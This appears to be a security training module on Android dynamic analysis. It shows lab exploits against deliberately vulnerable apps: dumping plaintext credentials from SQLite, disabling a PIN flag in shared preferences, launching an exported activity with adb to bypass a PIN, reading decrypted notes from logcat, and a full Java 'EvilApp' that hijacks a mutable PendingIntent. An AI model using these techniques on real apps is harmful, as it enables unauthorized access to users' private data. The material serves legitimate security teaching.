<!-- htb-academy-module: 249 -->

# Introduction
---

Android Application Dynamic Analysis is a method for evaluating the security and performance of an Android application by examining its behavior during runtime. Unlike static analysis, dynamic analysis involves interacting with and monitoring the application while running, either on an emulator or a real device. The primary goal of dynamic analysis is to identify security vulnerabilities, runtime errors, and performance issues that only become apparent during the application's execution. This process is crucial for detecting issues related to data handling, user interface, interaction with other apps and system components, and network communication. As with static analysis, dynamic analysis is also a key part of comprehensive security auditing, complementing static analysis by revealing issues that are only observable in an app's live environment. In the following sections, we will explore various methodologies for performing dynamic analysis on Android applications, covering several different scenarios and topics using a variety of techniques and tools. But first, let's take a look at some key points of the dynamic analysis.

#### Benefits of Dynamic Analysis

|**Benefit**|**Description**|
|-|-|
| `Real-Time Vulnerability Detection` | Dynamic analysis allows you to identify vulnerabilities that only become apparent during the execution of the application. This includes runtime errors, memory leaks, and other issues that cannot be detected through static analysis. |
| `Understanding Application Behavior` | It helps in understanding how the application interacts with various system components, other applications, and external servers. This is crucial for identifying potential security risks in these interactions. |
| `Testing Under Different Conditions` | Dynamic analysis enables testing the application under different network conditions, hardware configurations, and user interactions, ensuring that the application behaves as expected in a variety of real-world scenarios. |
| `Security of Sensitive Data` | It helps ensure that sensitive data and personal information are handled securely by the application, particularly during data transmission and storage. |

#### How it Works

Dynamic Analysis tools interact with a running instance of an application to identify potential security and performance issues. These tools focus on observing and manipulating the application's behavior during execution, using techniques like instrumentation, network traffic sniffing, and user interaction simulation. For Android apps, dynamic analysis typically involves monitoring the app as it runs on either an emulator or a real device.

The process involves tracking the app's interactions with the Android operating system, other installed applications, and remote servers. Tools used in dynamic analysis can intercept and log network requests and responses, monitor system logs, and track API calls. They may also simulate user interactions or manipulate runtime data to test the app's response to unexpected or malicious input.

#### Types of Vulnerabilities that Dynamic Analysis Can Detect

|**Benefit**|**Description**|
|-|-|
| `Runtime Permission Abuse` | Improper use of Android runtime permissions, allowing the app to access more data than required or misuse granted permissions. |
| `Improper Handling of Intents` | Vulnerabilities related to how the app processes intents, potentially leading to intent interception or injection attacks. |
| `Insecure Data Transmission` | Detecting unencrypted or poorly encrypted data being sent over the network during app operation. |
| `Insecure Storage of Sensitive Information` | Detecting sensitive information, such as personal data, credentials, and financial information, that are stored insecurely on the device. |
| `Authentication and Session Management Flaws` | Issues with how the app manages user sessions and authentication, especially when interacting with remote servers. |
| `Leakage of Sensitive Information` | Unintended disclosure of sensitive information through logs, UI components, or other runtime interactions. |
| `Dynamic Code Execution` | Identifying issues related to the dynamic execution of code (e.g., loading an external library dynamically at runtime), which can be a vector for various security attacks. |

#### Preparing the Testing Environment

In order to proceed with testing Android apps dynamically, we will need to set up an emulator. We can find all the steps for setting up an emulator by looking back to the [Android Emulators](https://academy.hackthebox.com/module/195/section/2236) section of the `Android Fundamentals` module. In the following example, we will be using an AVD (Android Virtual Device | Pixel 7a Google APIs) so we can have access to the application's internal and external storage.


# Enumerating Local Storage
---

Enumerating local storage is a key part of dynamic analysis in Android applications. It's important to understand how an app handles data on the device, as this can reveal potential security risks. Android apps use several storage mechanisms—such as databases, shared preferences, and app-specific external directories—to manage and persist data. By examining these, we can uncover sensitive information that may be exposed, data stored insecurely, or possible entry points for attackers. The goal is to understand how local storage is used and how to effectively analyze it for security flaws.

In Android, local storage encompasses the various methods and locations on a device that applications use to store and access data. It is generally divided into two main categories: `internal storage` and `external storage`.

#### Internal Storage

`Internal storage` refers to the private area allocated to each application on an Android device, where it can securely store data. On non-rooted, standard Android devices, this area is inaccessible to other apps and users, ensuring high security and privacy. This makes it ideal for storing sensitive information like user preferences, app settings, and small data files specific to the app.

However, rooted devices allow users and other apps to access all file system areas, including other apps' internal storage spaces. Once the app is uninstalled, data stored in this area is deleted.

#### External Storage

`External storage` refers to storage spaces that are not exclusively tied to the app, like SD cards or shared internal partitions. This space is less secure and thus suitable for less sensitive data like media files or documents shared between apps. Since this partition is part of the device's overall internal memory but not confined to the app's private storage area, it is generally more reliable and secure than removable storage like an SD card but still less secure than `app-specific internal storage`. The `App-specific internal storage` is, even though is located in the `external storage`, it is designed to be accessible only by the app itself, offering a higher level of security for sensitive data.

Applications that store data on `external storage` must properly manage permissions to prevent unauthorized access, as accessibility depends on factors such as user-granted permissions and the presence of a physical SD card. Unlike `internal storage` and `app-specific internal storage`, data stored in this partition can remain on the device even if the app is uninstalled. In the following examples, we will examine three different cases of applications that improperly store sensitive data in both internal and external storage. 

---
## Databases

Most Android applications use databases to store structured data. In this example, we'll explore how to access and analyze these databases and identify potential misconfigurations or mishandling of sensitive data. We will primarily use an Android Virtual Device (AVD), though the process is compatible with any other Android device, physical or emulated. Let's connect to the device via ADB and install the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

We can now run the application on the device.

![MyPassManager login screen. Enter master password to access the app. Login button below.](images/module-249-001.png)

Here, the password manager application asks the user for the master password to log in. Let's investigate the application's local storage and see if any information is stored there. We can get a shell as the user `root` using the commands below.

```shell
adb root
adb shell

root:/#
```

We can now execute commands interactively in the remote device as the user root. In order to search the application's local storage, we need root access to the device, and we also need to know the application's package name. Since we already have root access, let's issue the following command to get the package name while the app is running on the device.

#### Android Shell
```shell
root:/# dumpsys activity activities | grep VisibleActivityProcess

VisibleActivityProcess:[ ProcessRecord{4b8a399 2263:com.hackthebox.mypassmanager/u0a111}]
```

The above command can be an efficient way to identify apps that are actively running with a UI. Since this is the only app with a UI running on the device, the results reveal the application's package name `com.hackthebox.mypassmanager`. We can list the content of the application's local storage by executing the following command.

#### Android Shell
```shell
root:/# ls -l /data/data/com.hackthebox.mypassmanager

total 16
drwxrws--x 2 u0_a111 u0_a111_cache 4096 2024-01-10 18:51 cache
drwxrws--x 2 u0_a111 u0_a111_cache 4096 2024-01-10 18:51 code_cache
drwxrwx--x 2 u0_a111 u0_a111       4096 2024-01-10 20:34 databases
drwxrwx--x 2 u0_a111 u0_a111       4096 2024-01-10 19:10 files
```

Along with other directories, the directory `databases` is also listed. Reading the content of this directory reveals the following files.

#### Android Shell
```shell
root:/# ls -l /data/data/com.hackthebox.mypassmanager/databases/

total 16
-rw-rw---- 1 u0_a111 u0_a111 16384 2024-01-10 20:34 SecureVault.db
-rw-rw---- 1 u0_a111 u0_a111     0 2024-01-10 20:34 SecureVault.db-journal
```

We can read the content of `.db` files using the pre-installed tool `sqlite3`.

#### Android Shell
```shell
root:/# sqlite3 /data/data/com.hackthebox.mypassmanager/databases/SecureVault.db

SQLite version 3.32.2 2021-07-12 15:00:17
Enter ".help" for usage hints.
sqlite>
```

Now, we are able to execute SQLite queries in the database `SecureVault.db`. Listing the tables of this database reveals the following.

#### Android Shell
```shell
sqlite> .tables

android_metadata  credentials 
```

Let's try to read the content of the table `credentials`.

#### Android Shell
```shell
sqlite> select * from credentials;

1|bob@evilcorp.com|password123
2|john2@evilcorp.com|my_evil_pass!@#
3|max@evilcorp.com|4_Str0ng_P@sSw0rd!
```

The table contains the user's credentials for various apps in a non-encrypted format. Using this methodology, we bypassed the use of the master password and got access to the credentials directly. Information stored in local databases can often be encrypted. This means that pen-testers often have to combine static analysis to read the source code and find any potential encryption keys, along with reading the content of the local databases.

---
## Shared Preferences

`Shared Preferences` is another common storage method used for storing key-value pairs. This example will demonstrate how to enumerate shared preferences and discuss the implications of insecure storage practices. The following application is the same password manager app, but this time, a feature allows the user to log in using a passcode instead of a master password.

![MyPassManager2 login screen. Enter pass code to access the app. Login button below.](images/module-249-002.png)

Assuming we are still connected to the device and can execute shell commands over ADB as the root user, let's list the local storage content of the application `MyPassManager2`. First, we need to find the app's package name, so we execute the following while the app is running.

#### Android Shell
```shell
root:/# dumpsys activity activities | grep VisibleActivityProcess

VisibleActivityProcess:[ ProcessRecord{7ed3bad 3619:com.hackthebox.mypassmanager2/u0a114}]
```

Then, we execute the following to list the app's local storage content.

#### Android Shell
```shell
root:/# ls -l /data/data/com.hackthebox.mypassmanager2/

total 16
drwxrws--x 2 u0_a114 u0_a114_cache 4096 2024-01-11 12:36 cache
drwxrws--x 2 u0_a114 u0_a114_cache 4096 2024-01-11 12:36 code_cache
drwxrwx--x 2 u0_a114 u0_a114       4096 2024-01-11 12:40 files
drwxrwx--x 2 u0_a114 u0_a114       4096 2024-01-11 12:40 shared_prefs
```

The output reveals the directory `shared_prefs`. As we mentioned, this is used from the app to store small collections of key-value pairs. Listing the content of this directory reveals the file `app_properties.xml`.

#### Android Shell
```shell
root:/# ls -l /data/data/com.hackthebox.mypassmanager2/shared_prefs/

total 4
-rw-rw---- 1 u0_a114 u0_a114 120 2024-01-11 12:40 app_properties.xml
```

We can read the content of this file by using the `cat` command.

#### Android Shell
```shell
root:/# cat /data/data/com.hackthebox.mypassmanager2/shared_prefs/app_properties.xml

<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <boolean name="pinLockStatus" value="true" />
</map>
```

This XML file contains the boolean key-value pair `<boolean name="pinLockStatus" value="true" />`. Let's try to change the value to `false` and see if we can bypass the passcode authentication step. We can change the value to `false` using the `vi` editor, which is pre-installed on the device.

#### Android Shell
```shell
root:/# vi /data/data/com.hackthebox.mypassmanager2/shared_prefs/app_properties.xml
```

Once we change it, it should appear like this.

#### Android Shell
```shell
root:/# cat /data/data/com.hackthebox.mypassmanager2/shared_prefs/app_properties.xml

<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <boolean name="pinLockStatus" value="false" />
</map>
```

Finally, we stop the application using the command below and tap it to start again.

#### Android Shell
```shell
root:/# am force-stop com.hackthebox.mypassmanager2
```

![MyPassManager2 screen displaying usernames and passwords for three accounts.](images/module-249-005.png)

The passcode authentication step has been successfully bypassed. We can see the user's saved passwords for other apps.

---
## App-Specific External Storage

Many apps use external storage to save larger datasets or share data between applications. In this example, we’ll explore the potential security risks associated with external storage and demonstrate how to inspect and analyze the contents of these directories. The following is a note-taking app that allows users to save notes on their devices.


![MyNoteBook app screen with a text field to write notes. Buttons for "Save" and "Notes" below.](images/module-249-004.png)

Tapping the `NOTES` button prompts the user for a PIN.

![My Note Book app screen with a prompt to enter a PIN. Options to "Cancel" or "OK." Text field for notes and buttons for "Save" and "Notes" below.](images/module-249-003.png)

Let's enumerate the device's storage to see if we can find where the app stores its notes. Enumeration of the directory `/sdcard/Android/data/`, which is the directory that hosts applications' specific files, reveals the directory `com.hackthebox.mynotebook`.

#### Android Shell
```shell
root:/# ls -l /sdcard/Android/data/

total 4
drwxrws--- 3 u0_a115 ext_data_rw 4096 2024-01-11 15:13 com.hackthebox.mynotebook
```

Listing its content will show the directories `files/MyPersonalNotes` that contain the following files.

#### Android Shell
```shell
root:/# ls -l /sdcard/Android/data/com.hackthebox.mynotebook/files/MyPersonalNotes/

total 12
-rw-rw---- 1 u0_a115 ext_data_rw  26 2024-01-11 15:13 Note_-225864789.txt
-rw-rw---- 1 u0_a115 ext_data_rw 230 2024-01-11 15:13 Note_309943672.txt
-rw-rw---- 1 u0_a115 ext_data_rw 157 2024-01-11 15:13 Note_311366182.txt
```

We can read the content of these files using the command `cat`.

#### Android Shell
```shell
root:/# cat /sdcard/Android/data/com.hackthebox.mynotebook/files/MyPersonalNotes/Note_311366182.txt

Grocery List:
- Milk
- Eggs
- Bread (whole grain)
- Apples
- Chicken breasts
- Green tea
- Almonds
- Greek yogurt
Remember to check for gluten-free options!
```

These `.txt` files contain the saved notes that users cannot see directly from the app without knowing the pin. This highlights the importance of securing external storage, as unprotected files can be accessed easily on rooted devices or through unauthorized apps.


# Exported Activities
---

In this section, we'll explore another important element of dynamic analysis: exported activities in Android applications. By default, activities are only accessible within their app. However, when the attribute `exported` of an activity is set to `true`, then it can be invoked by other applications or components. Even though this is a useful feature, it can expose the app to security risks. Exported activities that lack adequate security can often become the target of malicious `intents`, eventually leading to unauthorized access. The following example demonstrates how to identify and exploit applications with insecure exported activities. Recognizing and testing these vulnerabilities is essential for a thorough security assessment.

---
## Exploiting Insecure Exported Activities

In this example, we will primarily use an Android Virtual Device (AVD), though the process is compatible with any other Android device, physical or emulated. Let's connect to the device via ADB and install the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

We can now run the application on the device.

![MyNoteBook app screen with a text field to write notes. Buttons for "Save" and "Notes" below.](images/module-249-007.png)

This note-taking application allows users to save notes on their devices.

![My Note Book app screen with a prompt to enter a PIN. Options to "Cancel" or "OK." Text field for notes and buttons for "Save" and "Notes" below.](images/module-249-006.png)

When the user taps the `NOTES` button to access saved notes, the app prompts for a PIN. To continue enumerating the application, we can retrieve its package name by running the following command while the app is active.

```shell
adb root
adb shell
adb shell dumpsys activity activities | grep VisibleActivityProcess

VisibleActivityProcess:[ ProcessRecord{8f86b89 6255:com.hackthebox.myapp/u0a120}]
```

Enumeration of the app-specific external storage reveals the following files.

```shell
adb shell ls -l /sdcard/Android/data/com.hackthebox.myapp/files/MyPersonalNotes/

total 12
-rw-rw---- 1 u0_a120 ext_data_rw 230 2024-01-14 11:42 Note_309943672.txt
-rw-rw---- 1 u0_a120 ext_data_rw 157 2024-01-14 11:42 Note_311366182.txt
-rw-rw---- 1 u0_a120 ext_data_rw  45 2024-01-14 11:42 Note_347233492.txt
```

The content of the notes, however, is encrypted.

```shell
adb shell cat /sdcard/Android/data/com.hackthebox.myapp/files/MyPersonalNotes/Note_347233492.txt

8TdgmUdOHv4IBm/7F9OltLJzEUFcoc+QgHXTqPpHjic=
```

Let's use JADX to read the app's source code. Reading the code in `MainActivity` confirms that the notes are saved in the app-specific external directory of the device.

![Code editor showing Java method saveNoteToFile in MainActivity. It generates a note identifier, checks if the note exists, and writes to a file. Displays success or failure messages. File structure on the left.](images/module-249-010.png)

Reading the content of the `NoteListActivity`, the activity that lists the notes on the screen, we can see that the user's PIN is checked again before listing the content. This additional check protects the activity's content from unauthorized access by users or apps attempting to bypass the PIN prompt.

![Code editor showing Java method onCreate in NotesListActivity. It sets the content view, checks a user PIN, and initializes a RecyclerView with a NotesAdapter. File structure on the left.](images/module-249-009.png)

However, the `NoteContentActivity` behaves differently in this regard. In this activity, we notice no checking functionality for the user's PIN, and the `readNoteContent()` method that lists the content of the files is called directly within the `onCreate()` method, with the only requirement being the parameter `getIntent().getStringExtra("filename")`, which is most likely the name of the file containing the notes.

![Code editor showing Java method onCreate in NoteContentActivity. It sets the content view and reads note content into a TextView. Catches exceptions. File structure on the left.](images/module-249-008.png)

This means that we might be able to bypass the PIN check of the application's main screen and start the activity directly using a custom app or ADB. Accessing activities in this manner also requires the `exported` attribute in the app's `AndroidManifest.xml` file to be set to `true`. The following line confirms this. 

```xml
<activity android:name="com.hackthebox.myapp.NoteContentActivity" android:exported="true"/>
```

![AndroidManifest.xml file showing application settings and activities. NoteContentActivity and MainActivity are exported, while NotesListActivity is not. File structure on the left.](images/module-249-011.png)

Earlier, during storage enumeration, we discovered the names of the note files. Now, we can attempt to access the `NoteContentActivity` directly using ADB. The command below launches the activity and passes the filename `Note_347233492.txt` as a parameter.

```shell
adb shell am start -n com.hackthebox.myapp/.NoteContentActivity --es filename "Note_347233492.txt" 

Starting: Intent { cmp=com.hackthebox.myapp/.NoteContentActivity (has extras) }
```

![MyNoteBook app screen displaying a note with the text "HTB" followed by redacted content.](images/module-249-012.png)

This successfully bypasses the PIN check, granting direct access to the contents of the note.


# Insecure Logging
---
In this section, we'll analyze the concept of insecure logging in Android applications and its potential impact. Insecure logging occurs when sensitive information is unintentionally recorded through the application’s logging mechanism. This may include user credentials, payment details, or other personal data handled by the app.

The primary tool used to exploit this vulnerability is Logcat. Logcat is a command-line utility included in the Android SDK that captures system message streams, including logs generated by the application via the `Log` class. These logs are invaluable for developers during debugging, but they can also be a goldmine for penetration testers if they contain sensitive information. When an application logs sensitive data, it may become accessible to anyone with physical access to the device or to other applications running on the same device. Such exposure can significantly increase the risk of a security breach.

The Android logging system consists of a series of structured circular buffers managed by the system process `logd`. The number and types of buffers are fixed and defined by the system. Below are some of the most relevant buffers.

|**Buffer**|**Description**|
|-|-|
| `main` | Stores most application logs. | 
| `system` | Stores messages originating from the Android OS. | 
| `crash` | Stores crash logs. | 

In the upcoming example, we'll examine an application that logs sensitive information and walk through how to identify these log entries using static analysis and Logcat. Before diving into the analysis, let's review a table of commonly used Logcat filters, which can help refine log output based on specific criteria:

|**Filter**|**Description**|**Code**|**Command**|
|-|-|-|-|
| `Verbose` | Shows all log messages (default). | `Log.v(TAG, "Your verbose message");` | `adb logcat '*:V'` |
| `Debug` | Displays log messages that are only useful during development. | `Log.d(TAG, "Your debug message");` | `adb logcat *:D` |
| `Info` | Shows general log messages useful for understanding the application's state. | `Log.i(TAG, "Your info message");` | `adb logcat '*:I'` |
| `Warn` | Displays possible issues that are not yet errors. | `Log.w(TAG, "Your warning message");` | `adb logcat '*:W'` |
| `Error` | Shows issues that have caused errors. | `Log.e(TAG, "Your error message");` | `adb logcat '*:E'` |
| `Fatal` | Displays severe error messages that have caused the process to abort. | `Log.wtf(TAG, "Your fatal error message");` | `adb logcat '*:F'` |
| `Silent` | Shows no log messages. This filter completely silences the log output. | `-` | `adb logcat '*:S'` |

---
## Reading Application Logs

In this example, we'll use an Android Virtual Device (AVD), though the same approach applies to any rooted or emulated Android device. First, let's connect to the device via ADB and install the target application:

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Running the application, we see it can generate tokens for any usage.

![MyNoteBook app screen with a text field to write notes. Buttons for "Save" and "Notes" below.](images/module-249-014.png)

Similar to previous cases, the app requires a PIN to access saved notes:

![My Note Book app screen with a prompt to enter a PIN. Options to "Cancel" or "OK." Text field for notes and buttons for "Save" and "Notes" below.](images/module-249-013.png)

Let's get the application's package name using the command below while the app is running, so we can further enumerate it.

```shell
adb root
adb shell
adb shell dumpsys activity activities | grep VisibleActivityProcess

VisibleActivityProcess:[ ProcessRecord{8f86b89 6255:com.hackthebox.myapp/u0a120}]
```

Listing the content of the app-specific external storage reveals the following files.

```shell
adb shell ls -l /sdcard/Android/data/com.hackthebox.myapp/files/MyPersonalNotes/

total 12
-rw-rw---- 1 u0_a121 ext_data_rw  45 2024-01-16 13:30 Note_-2074205319.txt
-rw-rw---- 1 u0_a121 ext_data_rw 230 2024-01-16 13:30 Note_309943672.txt
-rw-rw---- 1 u0_a121 ext_data_rw 157 2024-01-16 13:30 Note_311366182.txt
```
Reading the content of any of these files reveals only encrypted data:

```shell
adb shell cat /sdcard/Android/data/com.hackthebox.myapp/files/MyPersonalNotes/Note_-2074205319.txt

NVtNyfHvEvK+Hg2wDJi9AYRckvLnjr19ClYVG7svSx0=
```

To better understand the app’s behavior, we'll reverse-engineer it  using JADX:.

```shell
jadx-gui myapp.apk
```

![Code editor showing Java code in MainActivity. It sets an OnClickListener for a button to call promptPin(). File structure on the left.](images/module-249-022.png)

Reviewing the `MainActivity` code reveals that tapping the `buttonNotes` UI element calls the `promptPin()` method:

![Code editor showing Java method promptPin() in MainActivity. It creates an AlertDialog with an EditText for PIN entry, and "OK" and "Cancel" buttons. File structure on the left.](images/module-249-021.png)

If a PIN is given, the method `m135lambda$promptPin$0$comhacktheboxmyappMainActivity()` will be called, which in turn will call the method `checkPin()`.

![Code editor showing Java method checkPin() in MainActivity. It verifies a PIN and starts NotesListActivity if correct, otherwise shows "Incorrect Pin" message. File structure on the left.](images/module-249-020.png)

As shown in the picture above, the method `checkPin()` will check if the PIN is correct, and if it is, the `NotesListActivity` will be called with the `userPin` variable passed as a parameter.

![Code editor showing Java methods onCreate and readNotes() in NotesListActivity. onCreate sets up a RecyclerView and checks a user PIN. readNotes() loads files into noteList. File structure on the left.](images/module-249-019.png)

Within `NotesListActivity`, the PIN is validated again, and if successful, the available note files are displayed. When the user selects a note, the app starts `NoteContentActivity`, passing both the filename and the PIN:

![Code editor showing Java methods onItemClick and openNoteContent in NotesListActivity. onItemClick opens note content by starting NoteContentActivity with filename and user PIN. File structure on the left.](images/module-249-018.png)

Examining `NoteContentActivity`, the `onCreate()` method reveals that the `checkPin()` method is invoked after the note content is read:

![Code editor showing Java method onCreate in NoteContentActivity. It sets the content view, reads note content, checks user PIN, and displays the note in a TextView. Catches exceptions. File structure on the left.](images/module-249-017.png)

This means the content is processed before the PIN is validated. However, the user is redirected back to the main screen before they can view the notes. Further inspection of `readNoteContent()` shows that the app logs the decrypted content using `Log.d()`:

![Code editor showing Java method readNoteContent in NoteContentActivity. It reads a file line by line, appends content to a StringBuilder, and decrypts if necessary. Catches IO exceptions. File structure on the left.](images/module-249-016.png)

This line logs the `decrypt` variable, which likely contains the plaintext content of the note. Simply tapping the NOTES button won't reach this point in the code unless the correct PIN is provided. But because `NoteContentActivity` is marked as exported in the `AndroidManifest.xml`, we can access it directly:

![AndroidManifest.xml file showing application settings and activities. NoteContentActivity and MainActivity are exported, while NotesListActivity is not. File structure on the left.](images/module-249-015.png)

Since the activity is exported, it can be started externally using ADB. To do this, we'll need two parameters: the filename, which we found earlier during enumeration, and the PIN. Before launching the activity, let’s start Logcat to capture the log output. We could use a broad filter like adb `logcat '*:D'`, but since we already know the tag is `Debug note:`, we can use `grep` for more focused output:

```shell
adb logcat '*:D' | grep 'Debug note: '

```

Now let's launch the `NoteContentActivity` directly via ADB:

```shell
adb shell am start -n com.hackthebox.myapp/.NoteContentActivity --es filename "Note_-2074205319.txt" --es userPin "00000000"

Starting: Intent { cmp=com.hackthebox.myapp/.NoteContentActivity (has extras) }
```

Back in the Logcat output, we can now see the logged content of the note.

```shell
adb logcat '*:D' | grep 'Debug note: '

01-17 10:34:13.598  8392  8392 D Debug note: : NVtNyfHvEvK+Hg2wDJi9AYRckvLnjr19ClYVG7svSx0=
01-17 10:34:13.598  8392  8392 D Debug note: : HTB{N0t3s_4r3_l0gg3d!!}
```


# Pending Intents
---

In Android, a `PendingIntent` is a special type of Intent that allows an action to be performed at a later time on behalf of your application. It acts as a token that can be passed to components like the notification manager, alarm manager, or  other apps, allowing them to execute predefined code using your app's permissions. PendingIntents can be configured as mutable, meaning they can be modified after creation. A `mutable` PendingIntent allows changes to its contents—such as extras or intent components—after it has been created. This differs from the default immutable PendingIntent, which cannot be altered. 

`Mutable PendingIntents` were introduced in Android 12 (API level 31) to provide more flexibility in specific use cases. However, this added flexibility also introduces security risks. For instance, if an application frequently needs to update the contents of a PendingIntent, using a mutable one allows for those updates without needing to recreate it each time. While convenient, this can also open the door to unintended behavior.

Because a mutable PendingIntent can be modified, it may be vulnerable to abuse by other apps or processes. A malicious actor could intercept and alter the PendingIntent, potentially redirecting it to execute unauthorized actions using the original app's permissions. For example, the Intent could be changed to launch an activity under the attacker's control, leading to data exposure or manipulation of functionality.

In the following example, we will examine an application that uses a mutable PendingIntent to transmit sensitive information, highlighting the risks introduced by this feature.

---
## Exploiting Mutable PendingIntents

In this example, we will primarily use an Android Virtual Device (AVD), though the process is compatible with any other Android device, physical or emulated. Let's connect to the device via ADB and install the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

After launching the application, we see that it can generate tokens for general use.

![Welcome screen for an app that generates tokens or secrets. Includes updates about beta features and a "Generator" button.](images/module-249-024.png)

The description also indicates that certain features—specifically, those related to token requests from other applications—are still in testing. This suggests the app may expose token functionality to third parties. Tapping the `GENERATE` button brings up a screen where users can enter their personal details to request a token.

![Form to generate a token for a standard user. Fields for name, email, password, and age range. "Get Token" button and disabled "Full Access" button. Token displayed below.](images/module-249-023.png)

Filling in the fields and tapping the `GET TOKEN` button returns the token shown above. There is also a `FULL ACCESS` button, which appears to have been disabled in recent app updates, likely because users no longer require access to sensitive data. To investigate further, we can examine the app's source code using JADX to determine whether there are alternative ways to access this otherwise restricted data.

```shell
jadx-gui myapp.apk
```

![Code editor showing Java method onPause in MainActivity. It creates intents for MenuActivity and broadcasts an intent with a handler for delayed execution. File structure on the left.](images/module-249-028.png)

Reading the content of the `onPause()` method, we can understand the following.

#### PendingIntent Creation

An Intent is created targeting `MenuActivity.class`, and a custom action `com.example.waiting.MENU_ACTION` is set. In Android, an action describes the operation to be performed, helping the system and other components understand how to handle the Intent. A PendingIntent named `activity` is then created with this intent, and the flag `33554432` is set. A quick search confirms this value corresponds to `FLAG_MUTABLE`.

![Google search results for "pending intents 33554432" showing a link to Android Developers documentation on PendingIntent with details about the constant value and flag.](images/module-249-027.png)

The official Android documentation shows that `33554432` is the integer representation of the `FLAG_MUTABLE`.

![Documentation for FLAG_MUTABLE in Android. Indicates PendingIntent should be mutable, not combinable with FLAG_IMMUTABLE. Requires explicit specification from API level 31. Constant value: 33554432.](images/module-249-026.png)

This indicates that the PendingIntent can be modified after it's created.

#### Setting up a Repeating Broadcast

Next, an Intent named `intent2` is created with the action `com.example.waiting.RECEIVED`. The previously created PendingIntent is attached to intent2 as an extra using the key `com.example.waiting.INTENT`. A Handler is then used to schedule a `Runnable` that runs after 5 seconds (5000 ms). The Runnable sends a broadcast containing intent2, and then reschedules itself, creating a repeating loop that executes every 5 seconds.

|||
|-|-|
| `1` | The method `MainActivity.this.sendBroadcast()` is invoked, sending a broadcast containing the contents of `intent2` (which includes the `PendingIntent`) |
| `2` | The `Runnable` interface then creates a loop, sending the broadcast every 5 seconds via `handler.postDelayed(this, 5000L);`. |

In summary, when `MainActivity` goes into the background, the code sets up a repeating broadcast that is sent every 5 seconds, and this broadcast contains a `Mutable PendingIntent` that points to `MenuActivity`. This might refer to the app's mechanism to provide tokens to third-party apps.

Inspecting the `MenuActivity` code, we find that each time the activity is launched, it checks whether the received `Intent` contains a boolean extra with the key `"Secret"` set to `true`.

![Code editor showing Java code in MenuActivity. It checks for a "Secret" extra, starts SecretActivity, and uses a handler for delayed execution. File structure on the left.](images/module-249-025.png)

This logic is implemented with:

```java
if (getIntent().getBooleanExtra("Secret", false))
```

If `"Secret"` is true, a new Intent is created to launch `SecretActivity`.

To review `SecretActivity`, we must switch to the `Simple` view in JADX, since the Code view appears heavily obfuscated. This option is located at the bottom of the JADX interface.

![Code editor showing Java method onCreate in SecretActivity. It sets the content view, updates a TextView, and uses conditional logic with handlers for delayed execution. File structure on the left.](images/module-249-029.png)

Inside the `onCreate()` method of `SecretActivity`, we see the following.

```java
String r1 = new com.example.waiting.Secrets().getdxXEPMNe();
r0.setText(r1);
```

This shows that the method `getdxXEPMNe()` returns a string value—possible something sensitive—that is then displayed. Declared as a native method, its native library `Secrets` is loaded via the line below.

```java
System.loadLibrary("secrets");
```

![Code editor showing Java class Secrets in com.example.waiting. It includes a static initializer loading a library and a native method getdxXEPMNe(). File structure on the left.](images/module-249-030.png)

In summary, the activity loads a native library named `secrets` using `System.loadLibrary();`, and declares a native method `getdxXEPMNe()` as seen in the line `public final native String getdxXEPMNe();`. This indicates that the string displayed by `SecretActivity` is retrieved directly from the native `secrets` library.

---

Overall, the app is designed to respond to specific broadcasts from third-party applications. The broadcasts trigger a `Mutable PendingIntent`, which then calls code that retrieves and displays a value from the native library. We can simulate this behavior by creating a custom app that sends a crafted broadcast containing the original app's `PendingIntent` as an extra.

First, create a new Java project in Android Studio with an Empty Views Activity, and name it `EvilApp`. Then, replace the content of `MainActivity.java` with the following code:

```java
package com.example.evilapp;

import android.content.IntentFilter;
import android.os.Bundle;
import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {
    MyReceiver myReceiver = new MyReceiver();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
    }

    @Override
    public void onStart() {
        super.onStart();
        // Create a receiver
        IntentFilter filter = new IntentFilter("com.example.waiting.RECEIVED");
        registerReceiver(this.myReceiver, filter, RECEIVER_EXPORTED);
    }

    @Override // androidx.appcompat.app.AppCompatActivity, androidx.fragment.app.FragmentActivity, android.app.Activity
    public void onStop() {
        super.onStop();
        unregisterReceiver(this.myReceiver);
    }
}
```

This activity dynamically registers a broadcast receiver `MyReceiver` to listen for intents with the action `com.example.waiting.RECEIVED`. When such a broadcast is received (e.g., from the Waiting app), MyReceiver will handle it.

Next, create the broadcast receiver itself. In Android Studio, go to `app -> java -> com.example.evilapp`, right-click the package, and select `New → Other → Broadcast Receiver`. Name the file MyReceiver and replace its contents with the following:

```java
package com.example.evilapp;

import androidx.appcompat.app.AppCompatActivity;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Handler;

public class MyReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        PendingIntent fromOtherApp = (PendingIntent) intent.getParcelableExtra("com.example.waiting.INTENT");
        System.out.println("Intent Received!");
        if(fromOtherApp != null){
            Runnable theTimeHasCome = new Runnable() {
                @Override
                public void run() {
                    try {
                        System.out.println("Broadcast activated");
                        //fromOtherApp.send();
                        Intent hijackIntent = new Intent();
                        hijackIntent.putExtra("Secret", true);
                        fromOtherApp.send(context.getApplicationContext(), 0, hijackIntent, null, null);
                        System.out.println("Pending Intent sent");
                    } catch (PendingIntent.CanceledException e) {
                        e.printStackTrace();
                    }
                }
            };
            (new Handler()).postDelayed(theTimeHasCome,2000);
        }
        else System.out.println("you shouldn't come here");
    }
}
```

The broadcast receiver is configured to listen for the custom broadcast action `com.example.waiting.RECEIVED`. When this broadcast is received, the receiver looks for a PendingIntent included under the key `com.example.waiting.INTENT`. If found, it crafts a new Intent with the extra field `"Secret": true` and sends it via the intercepted PendingIntent. This effectively hijacks the original app's behavior by triggering access to the secret content.

To execute the attack, start by launching the `Waiting` application. Once it opens, press the back button to send it to the background. As observed earlier, when the app is in the background, it continuously sends a broadcast every five seconds containing a PendingIntent that targets `MenuActivity`. Next, open Android Studio and run the `EvilApp` project by clicking the green play button at the top of the interface. Make sure the emulator or physical device selected is the same one running the `Waiting` app. Once the `EvilApp` is installed and running, wait a few seconds and then return to the `Waiting` application.

